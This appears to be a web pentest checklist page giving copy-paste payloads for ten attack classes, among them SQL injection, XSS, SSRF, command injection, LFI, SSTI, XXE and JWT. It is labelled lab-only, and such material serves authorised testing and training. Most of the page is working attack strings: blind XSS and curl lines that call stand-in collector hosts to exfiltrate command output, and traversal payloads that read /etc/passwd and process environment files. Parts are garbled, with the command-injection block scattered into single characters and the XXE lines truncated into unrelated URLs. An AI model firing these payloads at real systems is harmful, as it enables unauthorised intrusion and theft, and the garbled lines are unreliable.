<!-- status: done -->
## WEB-ACP-01 · Base payloads by class (detection-first) {#web-acp-01}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · 10 classes, detection probes first then exploitation. Cross-check with the main [Hunting Library](#web-hunt-index). **Verbatim — lab only.**

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

### SQL injection
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-01)

~~~~text
Copy-paste SQL injection payloads. Detection first, then DB-specific. Benign proof only.
Detect
'
''
' OR '1'='1
' AND '1'='2
1' ORDER BY 10-- -
" OR ""="
Auth bypass
' OR 1=1-- -
admin'-- -
' OR '1'='1'#
') OR ('1'='1
Union
' UNION SELECT NULL-- -
' UNION SELECT NULL,@@version,NULL-- -
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
Time-based (MySQL/PG/MSSQL/Oracle)
' OR SLEEP(5)-- -
'||pg_sleep(5)-- -
';WAITFOR DELAY '0:0:5'-- -
' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -
JSON/ORM/sort
orderBy=(CASE WHEN 1=1 THEN name ELSE id END)
{"sort":"name-- -"}
~~~~

### XSS
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-03)

~~~~text
Copy-paste XSS payloads by context. Benign alert/console marker only.
HTML body
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<iframe src=javascript:alert(1)>
Attribute breakout
"><svg onload=alert(1)>
" autofocus onfocus=alert(1) x="
'-alert(1)-'
JS context
';alert(1)//
</script><svg onload=alert(1)>
No-paren / filtered
<svg onload=alert1>
<svg><animate onbegin=alert(1)>
DOM / URL
#<img src=x onerror=alert(1)>
javascript:alert(1)
?returnUrl=javascript:alert(1)
Blind (external)
"><script src=//YOUR-COLLECTOR></script>
'"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

### SSRF
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-32)

~~~~text
Copy-paste SSRF payloads. Prove reach only. Benign proof only.
OOB detect
http://YOUR-COLLABORATOR/
http://YOUR-COLLABORATOR/?x=ssrf
Localhost/internal
http://127.0.0.1/
http://localhost/
http://127.1/
http://2130706433/
http://[::1]/
http://0.0.0.0/
Cloud metadata
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/ (Header: Metadata-Flavor: Google)
http://169.254.169.254/metadata/v1/ (DigitalOcean)
Allow-list bypass
http://ALLOWED@attacker.com
http://attacker.com#ALLOWED
http://ALLOWED.attacker.com
~~~~

### Command injection
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-04)

~~~~text
Copy-paste OS command-injection payloads. Benign id/whoami/OOB only.
Separators
; id
| id
|| id
& whoami
&& whoami
id
$(id)
%0a id
Blind/time
; sleep 5
& ping -c 5 127.0.0.1
$(sleep 5)
OOB
; nslookup whoami.YOUR-COLLAB
(curl YOUR-COLLAB/(id|base64))
Spaceless/filtered
cat${IFS}/etc/passwd
w'h'o'a'm'i
/???/??t /e??/p??swd
{cat,/etc/passwd}
(
𝑐
𝑢
𝑟
𝑙
𝑌
𝑂
𝑈
𝑅
−
𝐶
𝐿
𝐴
𝐵
(curlYOUR−COLLAB/(id|base64))
~~~~

### Path traversal / LFI
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-20)

~~~~text
Copy-paste traversal/LFI payloads. Read a harmless file only.
Basic
../../../../etc/hostname
../../../../etc/passwd
/etc/hostname
C:\windows\win.ini
Encoded
..%2f..%2f..%2fetc/passwd
..%252f..%252fetc/passwd
....//....//etc/passwd
..%c0%afetc/passwd
PHP wrappers
php://filter/convert.base64-encode/resource=index.php
/proc/self/environ
expect://id
Null/append bypass
../../etc/passwd%00
../../etc/passwd%00.png
~~~~

### SSTI
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-05)

~~~~text
Copy-paste template-injection probes by engine. Arithmetic/benign proof only.
Detect (polyglot)
${7*7}
{{7*7}}
<%= 7*7 %>
#{7*7}
${{7*7}}
@(7*7)
{{7*'7'}}
Jinja2 (Python)
{{config.items()}}
{{self.init.globals}}
{{request.application}}
Twig (PHP)
{{_self.env}}
{{dump(app)}}
Freemarker / Velocity (Java)
${product.class}
#set($x='')
${"freemarker.template.utility.Execute"?new()}
~~~~

### XXE
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-14)

~~~~text
Copy-paste XXE payloads. Benign file/OOB proof only.
In-band
<!DOCTYPE x [<!ENTITY e SYSTEM "https://app.notion.com
OOB / blind
<!DOCTYPE x [<!ENTITY % e SYSTEM "http://YOUR-COLLAB/x.dtd">%e;]>
<!ENTITY e SYSTEM "http://YOUR-COLLAB">
XInclude
<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="https://app.notion.com
SVG
<svg xmlns="http://www.w3.org/2000/svg"><!DOCTYPE...><text>&xxe;</text></svg>
~~~~

### NoSQL / LDAP / XPath
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-02)

~~~~text
Copy-paste non-SQL injection payloads. Benign proof only.
NoSQL (Mongo)
{"$ne":null}
{"user":"admin","pass":{"$ne":null}}
user[$ne]=x
pass[$regex]=^a
{"$where":"sleep(5000)"}
LDAP
)(uid=
)(|(uid=
admin)(&)
)(objectClass=
XPath
' or '1'='1
']|//user/*|a['
' or string-length(name(/*))=1 or '
~~~~

### Open-redirect / CRLF
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-22)

~~~~text
Copy-paste redirect and CRLF payloads. Benign proof only.
Open redirect
//evil.com
/\evil.com
https://target.com@evil.com
https://target.com.evil.com
%2f%2fevil.com
https:evil.com
JS redirect/XSS
javascript:alert(1)
data:text/html,<script>alert(1)</script>
CRLF
%0d%0aSet-Cookie:%20x=1
%0d%0aLocation:%20https://evil.com
%250d%250aSet-Cookie:%20x=1
~~~~

### File-upload & JWT
<span class="tag">`[AdvWebPentestChecklist]`</span> · also see [payload bank](#web-hunt-34)

~~~~text
Copy-paste upload bypasses and JWT attacks. Benign proof only.
Upload extension/type
shell.php%00.jpg
shell.pHp
shell.php.
shell.phtml
shell.php5
Content-Type: image/png on .php
Upload content/name
GIF89a;<?php echo 'X'; ?>
filename=../../avatar.php
<svg onload=alert(1)> (as .svg)
JWT
alg:none + empty signature
RS256->HS256 (public key as HMAC secret)
kid: ../../dev/null
hashcat -m 16500 token.jwt wordlist
~~~~
